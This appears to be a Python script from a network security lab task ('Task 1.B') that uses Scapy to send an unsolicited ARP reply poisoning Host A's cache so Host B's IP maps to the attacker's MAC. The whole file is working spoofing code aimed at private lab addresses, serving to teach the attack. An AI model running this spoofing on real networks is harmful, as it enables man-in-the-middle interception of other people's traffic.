"""
Task 1.B -- ARP Cache Poisoning via ARP Reply

Run from Host M. Sends an *unsolicited* ARP reply to Host A, claiming
Host B's IP maps to Host M's MAC address.

Unlike a request, a reply doesn't need Host A to have asked a question
first -- this is the more commonly exploited real-world variant, since
it doesn't depend on triggering any prior traffic from the victim.
"""

from scapy.all import *

arp_pkt = ARP()
arp_pkt.op = 2                          # 2 = ARP reply
arp_pkt.hwsrc = "02:42:0a:09:00:69"      # M's real MAC (attacker)
arp_pkt.psrc = "10.9.0.6"                # B's IP (the lie)
arp_pkt.pdst = "10.9.0.5"                # target: send it to A
arp_pkt.hwdst = "02:42:0a:09:00:05"      # A's real MAC (unicast reply)

ether_pkt = Ether()
ether_pkt.dst = "02:42:0a:09:00:05"      # A's real MAC at Ethernet layer too
pkt = ether_pkt / arp_pkt
sendp(pkt)

print("ARP reply spoof sent.")
